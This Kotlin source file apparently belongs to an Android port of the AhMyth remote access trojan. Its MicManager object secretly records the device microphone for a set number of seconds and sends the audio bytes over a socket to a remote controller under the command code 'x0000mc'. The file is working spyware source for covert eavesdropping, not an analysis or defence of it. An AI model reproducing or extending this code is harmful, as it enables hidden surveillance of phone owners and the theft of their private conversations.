package ahmyth.mine.king.ahmyth

import android.content.Context
import android.media.MediaRecorder
import android.util.Log
import org.json.JSONObject
import java.io.BufferedInputStream
import java.io.File
import java.io.FileInputStream
import java.util.Timer
import java.util.TimerTask
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers

object MicManager {

    private var audioFile: File? = null
    private var recorder: MediaRecorder? = null
    private var stopRecordingTask: TimerTask? = null

    fun startRecording(seconds: Int) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                LogUtils.d("MicManager", "startRecording", "Starting audio recording for $seconds seconds")
                val context = MainService.getContextOfApplication() ?: return@launch
                val dir = context.cacheDir

                audioFile = File.createTempFile("sound", ".mp4", dir)
                LogUtils.d("MicManager", "startRecording", "Audio file created: ${dir.absolutePath}")

                recorder = MediaRecorder().apply {
                    setAudioSource(MediaRecorder.AudioSource.MIC)
                    setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                    setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                    setOutputFile(audioFile!!.absolutePath)
                    prepare()
                    start()
                }

                stopRecordingTask = object : TimerTask() {
                    override fun run() {
                        stopRecording()
                    }
                }

                Timer().schedule(stopRecordingTask!!, seconds * 1000L.toLong())

            } catch (e: Exception) {
                LogUtils.e("MicManager", "startRecording", "Error starting recording", e)
            }
        }
    }

    private fun stopRecording() {
        try {
            recorder?.apply {
                stop()
                release()
            }
            recorder = null

            audioFile?.let { file ->
                sendVoice(file)
            }
            LogUtils.i("MicManager", "stopRecording", "Recording stopped, sending audio")
        } catch (e: Exception) {
            LogUtils.e("MicManager", "stopRecording", "Error stopping recording", e)
        }
    }

    private fun sendVoice(file: File) {
        CoroutineScope(Dispatchers.IO).launch {
            try {
                val size = file.length().toInt()
                val data = ByteArray(size)

                BufferedInputStream(FileInputStream(file)).use { buf ->
                    buf.read(data, 0, size)
                }

                val json = JSONObject()
                json.put("file", true)
                json.put("name", file.name)
                json.put("buffer", data)

                val socket = ConnectionManager.getSocket()
                socket?.emit("x0000mc", arrayOf(json))
                LogUtils.i("MicManager", "sendVoice", "Audio file sent: ${file.name}")
            } catch (e: Exception) {
                LogUtils.e("MicManager", "sendVoice", "Error sending voice", e)
            }
        }
    }
}